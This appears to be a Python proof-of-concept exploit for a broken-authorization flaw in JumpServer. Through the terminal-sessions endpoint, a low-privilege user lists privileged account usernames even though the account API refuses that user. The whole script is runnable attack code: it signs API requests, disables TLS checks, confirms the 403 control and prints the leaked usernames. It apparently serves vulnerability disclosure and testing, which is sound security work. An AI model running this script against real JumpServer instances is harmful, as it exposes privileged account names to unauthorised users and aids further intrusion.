#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — Broken authorization: a low-privilege user who cannot read the account
inventory (403 on /api/v1/accounts/accounts/) still enumerates privileged account usernames
via the terminal-sessions endpoint.

CWE-863 (Incorrect Authorization) / CWE-200 (Information Exposure).

Dynamically verified on official jumpserver/jms_all:v4.10.16: a non-superuser lacking
accounts.view_account (403 on the account API) read privileged account usernames from
/api/v1/terminal/sessions/.

AUTH: AccessKey (HTTP Signature) of the low-priv user (e.g. one holding terminal.view_session).

DEPENDENCY:  pip install requests drf-httpsig

USAGE:
    python3 poc_10_account_username_enum.py http://<target> --key <k> --secret <s>
"""
import argparse
import datetime

import requests
from httpsig.requests_auth import HTTPSignatureAuth

requests.packages.urllib3.disable_warnings()


def auth(key, secret):
    return HTTPSignatureAuth(key_id=key, secret=secret, algorithm="hmac-sha256",
                             headers=["(request-target)", "accept", "date"])


def headers(org):
    return {"Accept": "application/json", "X-JMS-ORG": org,
            "Date": datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--key", required=True)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--org", default="00000000-0000-0000-0000-000000000002")
    args = ap.parse_args()
    B = args.base_url.rstrip("/"); s = requests.Session(); s.verify = False
    A, H = auth(args.key, args.secret), headers(args.org)

    prof = s.get(B + "/api/v1/users/profile/", auth=A, headers=headers(args.org), timeout=15).json()
    print("[*] acting as %r  is_superuser=%s" % (prof.get("username"), prof.get("is_superuser")))

    # negative control: direct account API must be blocked
    c = s.get(B + "/api/v1/accounts/accounts/", auth=auth(args.key, args.secret),
              headers=headers(args.org), timeout=15)
    print("[*] CONTROL GET /api/v1/accounts/accounts/ -> %s (expected 403)" % c.status_code)

    # leak: terminal sessions expose account usernames
    r = s.get(B + "/api/v1/terminal/sessions/?limit=100", auth=auth(args.key, args.secret),
              headers=headers(args.org), timeout=15)
    print("[*] GET /api/v1/terminal/sessions/ -> %s" % r.status_code)
    if r.status_code != 200:
        print("[-] sessions endpoint not accessible: %s" % r.text[:200]); return
    rows = r.json().get("results", r.json() if isinstance(r.json(), list) else [])
    accounts = sorted({row.get("account") or row.get("account_id") or row.get("login_from")
                       for row in rows if isinstance(row, dict)} - {None})
    users = sorted({row.get("asset") for row in rows if isinstance(row, dict)} - {None})
    print("[+] LEAKED %d session records; sample account usernames: %s"
          % (len(rows), list(accounts)[:10]))
    if c.status_code == 403 and rows:
        print("[+] CONFIRMED: enumerated account usernames without accounts.view_account "
              "(direct account API was 403).")


if __name__ == "__main__":
    main()
